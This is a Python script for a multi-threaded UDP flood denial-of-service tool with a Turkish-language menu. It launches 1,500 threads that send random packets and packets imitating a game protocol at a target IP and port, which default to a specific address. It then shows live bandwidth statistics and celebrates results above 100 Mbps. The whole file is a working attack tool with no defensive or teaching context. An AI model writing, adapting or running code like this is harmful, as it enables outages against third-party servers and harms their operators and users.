import socket
import random
import time
import threading
import struct
import os
import sys

class SuperUDPAttack:
    def __init__(self):
        self.packets_sent = 0
        self.bytes_sent = 0
        self.running = False
        self.threads = []
        
    def clear_screen(self):
        os.system('clear')
    
    def display_banner(self):
        banner = """
╔══════════════════════════════════════════════╗
║              SÜPER UDP DDoS                 ║
║               💀 500+ Mbps 💀              ║
╚══════════════════════════════════════════════╝
        """
        print(banner)

    def udp_mega_flood(self, ip, port, thread_id):
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(0)
                packet_size = 1450
                for _ in range(100):
                    try:
                        data = os.urandom(packet_size)
                        sock.sendto(data, (ip, port))
                        self.packets_sent += 1
                        self.bytes_sent += packet_size
                    except:
                        break
                sock.close()
            except:
                pass

    def udp_mc_protocol_flood(self, ip, port, thread_id):
        magic = b'\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78'
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(0)
                packets = [
                    b'\x01' + struct.pack('>Q', int(time.time() * 1000)) + magic + struct.pack('>Q', 2),
                    b'\x05' + magic + struct.pack('>B', 84) + (b'\x00' * 500),
                    b'\x07' + magic + struct.pack('>I', 0) + struct.pack('>H', port) + struct.pack('>H', 1466) + b'\x00',
                    b'\x09' + struct.pack('>Q', random.randint(1, 1000000)) + struct.pack('>Q', int(time.time() * 1000)) + b'\x00'
                ]
                for _ in range(50):
                    for packet in packets:
                        try:
                            sock.sendto(packet, (ip, port))
                            self.packets_sent += 1
                            self.bytes_sent += len(packet)
                        except:
                            break
                sock.close()
            except:
                pass

    def show_stats(self, start_time, duration):
        while self.running:
            current_time = time.time()
            elapsed = current_time - start_time
            remaining = max(0, duration - elapsed)
            mb_sent = self.bytes_sent / (1024 * 1024)
            gb_sent = mb_sent / 1024
            mbps = (self.bytes_sent * 8) / (elapsed * 1000000) if elapsed > 0 else 0
            pps = self.packets_sent / elapsed if elapsed > 0 else 0
            
            self.clear_screen()
            self.display_banner()
            print("📊 CANLI İSTATİSTİKLER")
            print("=" * 50)
            print(f"⏰ Geçen Süre: {int(elapsed)}s / {duration}s")
            print(f"⏳ Kalan Süre: {int(remaining)}s")
            print(f"📦 Gönderilen Paket: {self.packets_sent:,}")
            print(f"💾 Gönderilen Veri: {mb_sent:,.0f} MB ({gb_sent:.1f} GB)")
            print(f"⚡ Bant Genişliği: {mbps:,.0f} Mbps")
            print(f"🎯 Paket/Saniye: {pps:,.0f}")
            print("=" * 50)
            print("⏹️ Durdurmak için Ctrl+C")
            time.sleep(1)

    def start_super_attack(self):
        self.clear_screen()
        self.display_banner()
        print("🎯 HEDEF BİLGİLERİ")
        print("-" * 50)
        ip = input("Sunucu IP: ").strip() or "194.58.66.44"
        port = int(input("Port: ").strip() or "7002")
        duration = int(input("Süre (saniye) (60): ").strip() or "60")
        
        mega_threads = 1000
        mc_threads = 500
        total_threads = mega_threads + mc_threads
        
        print(f"\n💀 SALDIRI AYARLARI")
        print("-" * 50)
        print(f"🎯 Hedef: {ip}:{port}")
        print(f"⏰ Süre: {duration}s")
        print(f"🧵 Toplam Thread: {total_threads:,}")
        print(f"🎯 Hedef: 500+ Mbps")
        print(f"\n🚀 SÜPER SALDIRI BAŞLATILIYOR...")
        print("3 saniye içinde başlayacak...")
        time.sleep(3)
        
        self.running = True
        self.packets_sent = 0
        self.bytes_sent = 0
        start_time = time.time()
        
        stats_thread = threading.Thread(target=self.show_stats, args=(start_time, duration))
        stats_thread.daemon = True
        stats_thread.start()
        
        print(f"\n🔥 {mega_threads:,} MEGA UDP thread başlatılıyor...")
        for i in range(mega_threads):
            thread = threading.Thread(target=self.udp_mega_flood, args=(ip, port, i+1))
            thread.daemon = True
            thread.start()
            self.threads.append(thread)
        
        print(f"🎮 {mc_threads:,} MC Protocol thread başlatılıyor...")
        for i in range(mc_threads):
            thread = threading.Thread(target=self.udp_mc_protocol_flood, args=(ip, port, i+1))
            thread.daemon = True
            thread.start()
            self.threads.append(thread)
        
        print(f"\n✅ {total_threads:,} THREAD BAŞLATILDI!")
        time.sleep(duration)
        self.running = False
        
        total_time = time.time() - start_time
        mb_sent = self.bytes_sent / (1024 * 1024)
        gb_sent = mb_sent / 1024
        mbps = (self.bytes_sent * 8) / (total_time * 1000000) if total_time > 0 else 0
        
        self.clear_screen()
        self.display_banner()
        print("📊 SALDIRI SONUÇLARI")
        print("=" * 50)
        print(f"⏱️ Toplam Süre: {int(total_time)}s")
        print(f"📦 Toplam Paket: {self.packets_sent:,}")
        print(f"💾 Toplam Veri: {mb_sent:,.0f} MB ({gb_sent:.1f} GB)")
        print(f"⚡ Ortalama Bant Genişliği: {mbps:,.0f} Mbps")
        print("=" * 50)
        
        if mbps > 100:
            print("🎉 MÜKEMMEL! 100+ Mbps başarıldı!")
        elif mbps > 50:
            print("✅ İYİ! 50+ Mbps başarıldı!")
        else:
            print("💤 DÜŞÜK! Ağ yavaş olabilir")
        
        input("\n🔙 Ana menüye dönmek için Enter...")

    def main_menu(self):
        while True:
            self.clear_screen()
            self.display_banner()
            print("📋 ANA MENÜ")
            print("-" * 40)
            print("1. 💀 SÜPER UDP SALDIRISI")
            print("2. ❌ ÇIKIŞ")
            print("-" * 40)
            choice = input("Seçim (1-2): ").strip()
            if choice == "1":
                self.start_super_attack()
            elif choice == "2":
                print("👋 Güle güle!")
                sys.exit(0)
            else:
                print("❌ Geçersiz seçim!")
                time.sleep(1)

if __name__ == "__main__":
    try:
        attack = SuperUDPAttack()
        attack.main_menu()
    except KeyboardInterrupt:
        print("\n⏹️ Saldırı durduruldu!")
    except Exception as e:
        print(f"❌ Kritik hata: {e}")